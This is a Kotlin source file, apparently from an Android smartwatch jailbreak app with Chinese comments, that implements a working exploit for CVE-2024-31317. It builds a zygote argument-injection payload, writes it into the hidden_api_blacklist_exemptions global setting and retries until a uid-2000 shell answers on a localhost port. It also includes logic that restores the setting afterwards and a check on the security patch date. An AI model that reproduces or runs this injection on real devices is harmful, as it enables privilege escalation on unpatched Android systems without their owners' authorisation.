package com.oww.jailbreak.root

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.SystemClock
import android.provider.Settings
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext
import java.net.InetSocketAddress
import java.net.Socket

/**
 * CVE-2024-31317：向 hidden_api_blacklist_exemptions 写入伪造的 zygote 参数。
 * system_server 的 ContentObserver 会把变化转发给 zygote，因此不需要拉起任何 Activity；
 * App 可以一直保持前台。
 *
 * 与官方 0.0.2 的 Cve31317.kt 对齐：
 *   1. 先清空 setting，制造“空 -> payload”的变化；
 *   2. 最多 3 轮：写 payload -> 等 5 秒 -> 10 次探测 5565/5555/5556；
 *   3. 每轮失败先清空 setting，再等 1.5 秒重新写；
 *   4. 无论成败、异常或取消，恢复原安全值并读回确认。
 *
 * Journal 只支持进程下次能够启动时恢复；它不能保证强杀或断电后的系统能自行开机。
 */
object CveBootstrap {
    private const val HIDDEN = "hidden_api_blacklist_exemptions"
    private const val PORT = 5565
    private val PORTS = intArrayOf(5565, 5555, 5556)
    private val activationMutex = Mutex()
    @Volatile private var settingGuard: HiddenApiSettingsGuard? = null
    private val _recoveryError = MutableStateFlow<String?>(null)
    val recoveryError = _recoveryError.asStateFlow()

    const val RECOVERY_COMMAND = "adb shell \"settings put global hidden_api_blacklist_exemptions ''\""
    private const val RECOVERY_HELP =
        "无法确认 hidden_api_blacklist_exemptions 已安全恢复，已阻止提权。请通过已授权的 ADB 执行：\n" +
            RECOVERY_COMMAND + "\n再执行 adb shell settings get global hidden_api_blacklist_exemptions，确认输出为空后再执行 adb reboot。"

    private fun guard(ctx: Context): HiddenApiSettingsGuard = settingGuard ?: synchronized(this) {
        settingGuard ?: run {
            val app = ctx.applicationContext
            val prefs = app.createDeviceProtectedStorageContext()
                .getSharedPreferences("cve_setting_recovery", Context.MODE_PRIVATE)
            HiddenApiSettingsGuard(
                store = object : HiddenApiSettingsGuard.Store {
                    override fun read(): String? = Settings.Global.getString(app.contentResolver, HIDDEN)
                    override fun write(value: String?): Boolean =
                        Settings.Global.putString(app.contentResolver, HIDDEN, value)
                },
                journal = object : HiddenApiSettingsGuard.Journal {
                    override fun load(): HiddenApiSettingsGuard.Baseline? =
                        if (prefs.getBoolean("pending", false)) {
                            HiddenApiSettingsGuard.Baseline(prefs.getString("baseline", null))
                        } else null
                    override fun save(baseline: HiddenApiSettingsGuard.Baseline): Boolean =
                        prefs.edit().putString("baseline", baseline.value).putBoolean("pending", true).commit()
                    override fun clear(): Boolean =
                        prefs.edit().remove("baseline").remove("pending").commit()
                },
            ).also { settingGuard = it }
        }
    }

    /** Available on unsupported devices too: a safety repair must precede the target gate. */
    suspend fun recoverUnsafeSetting(ctx: Context): String? = withContext(NonCancellable + Dispatchers.IO) {
        val safe = try {
            guard(ctx).recover().safe
        } catch (_: Exception) {
            false
        }
        RECOVERY_HELP.takeUnless { safe }.also { _recoveryError.value = it }
    }

    fun canWriteSecureSettings(ctx: Context): Boolean =
        ctx.checkSelfPermission(Manifest.permission.WRITE_SECURE_SETTINGS) ==
            PackageManager.PERMISSION_GRANTED

    /** 只做 TCP 连接测试，给 RootStatus/Shell 判断用；真正校验由 probeShell 做。 */
    fun isReady(): Boolean = try {
        Socket().use { s ->
            s.tcpNoDelay = true
            s.connect(InetSocketAddress("127.0.0.1", PORT), 500)
            true
        }
    } catch (_: Throwable) {
        false
    }

    fun startScriptPath(ctx: Context): String =
        java.io.File(ctx.getExternalFilesDir(null) ?: ctx.filesDir, "start.sh").absolutePath

    fun exportStartScript(ctx: Context): Boolean = runCatching {
        val f = java.io.File(startScriptPath(ctx))
        ctx.assets.open("start.sh").use { input ->
            f.outputStream().use { out -> input.copyTo(out) }
        }
        f.setExecutable(true, false)
        true
    }.getOrDefault(false)

    /** 真正验证 rootshell：连上后在 shell 里执行 id -u，必须返回 2000。 */
    private fun probeShell(): Boolean {
        for (port in PORTS) {
            var s: Socket? = null
            try {
                s = Socket()
                s.tcpNoDelay = true
                s.connect(InetSocketAddress("127.0.0.1", port), 1500)
                s.soTimeout = 2500
                val marker = "__P31317__"
                s.getOutputStream().write(("echo " + marker + "; id -u\n").toByteArray())
                s.getOutputStream().flush()
                val buf = StringBuilder()
                val tmp = ByteArray(1024)
                val deadline = SystemClock.elapsedRealtime() + 3000
                while (SystemClock.elapsedRealtime() < deadline) {
                    val n = try {
                        s.getInputStream().read(tmp)
                    } catch (_: java.net.SocketTimeoutException) {
                        continue
                    }
                    if (n < 0) break
                    buf.append(String(tmp, 0, n))
                    val i = buf.indexOf(marker)
                    if (i >= 0) {
                        val rest = buf.substring(i + marker.length).trim()
                        if (rest.startsWith("2000")) return true
                    }
                }
            } catch (_: Throwable) {
                // try next port
            } finally {
                runCatching { s?.close() }
            }
        }
        return false
    }

    private fun buildPayload(detach: String, elf: String): String = buildString {
        append("LClass1;->method1(\n")
        append("12\n")
        append("--runtime-args\n")
        append("--invoke-with\n")
        append(detach).append(' ').append(elf).append(' ').append(PORT).append(";\n")
        append("--setuid=2000\n")
        append("--setgid=2000\n")
        append("--runtime-flags=43267\n")
        append("--target-sdk-version=29\n")
        append("--nice-name=com.android.shell\n")
        append("--app-data-dir=/data/user/0/com.android.shell\n")
        append("--package-name=com.android.shell\n")
        append("--seinfo=platform:shell:targetSdkVersion=29:complete\n")
        append("android.app.ActivityThread\n")
    }

    suspend fun activate(ctx: Context): String? = activationMutex.withLock { activateLocked(ctx) }

    private suspend fun activateLocked(ctx: Context): String? = withContext(Dispatchers.IO) {
        recoverUnsafeSetting(ctx)?.let { return@withContext it }
        RootDeviceCheck.rejection()?.let { return@withContext it }
        if (!RootDeviceCheck.usesCveBootstrap()) {
            return@withContext "OWW211 仅使用 Shizuku，不执行 CVE 自举。请启动 Shizuku 并授权。"
        }
        if (probeShell()) {
            RootBridge.resetTcp()
            return@withContext null
        }
        if (!canWriteSecureSettings(ctx)) {
            return@withContext "缺少 WRITE_SECURE_SETTINGS，请先用 adb 执行 start.sh 激活"
        }
        val patch = Build.VERSION.SECURITY_PATCH ?: ""
        if (patch.isNotEmpty() && patch >= "2024-06-01") {
            return@withContext "安全补丁日期为 $patch，CVE-2024-31317 可能已修复"
        }

        val nativeDir = ctx.applicationInfo.nativeLibraryDir
        val detach = nativeDir + "/libdetach.so"
        val rootshell = nativeDir + "/librootshell.so"
        if (!java.io.File(detach).isFile || !java.io.File(rootshell).isFile) {
            return@withContext "CVE native 资产缺失：libdetach.so 或 librootshell.so"
        }
        val payload = buildPayload(detach, rootshell)

        val ok = try {
            guard(ctx).withTemporarySetting { put ->
                // Preserve the existing payload and timing; only guard its setting lifecycle.
                put("")
                delay(1000)
                var found = false
                repeat(3) outer@{
                    if (found) return@outer
                    put(payload)
                    delay(5000)
                    repeat(10) inner@{
                        if (found) return@inner
                        if (probeShell()) found = true else delay(1000)
                    }
                    if (!found) {
                        put("")
                        delay(1500)
                    }
                }
                found
            }
        } catch (cancelled: CancellationException) {
            recoverUnsafeSetting(ctx)
            throw cancelled
        } catch (_: Exception) {
            return@withContext recoverUnsafeSetting(ctx)
                ?: "CVE 设置写入或校验失败，已恢复安全值并停止本次操作。"
        }
        if (ok) {
            RootBridge.resetTcp()
            null
        } else {
            "3 轮 Zygote 注入均未得到 uid=2000 Shell；请重启手表后再试"
        }
    }
}
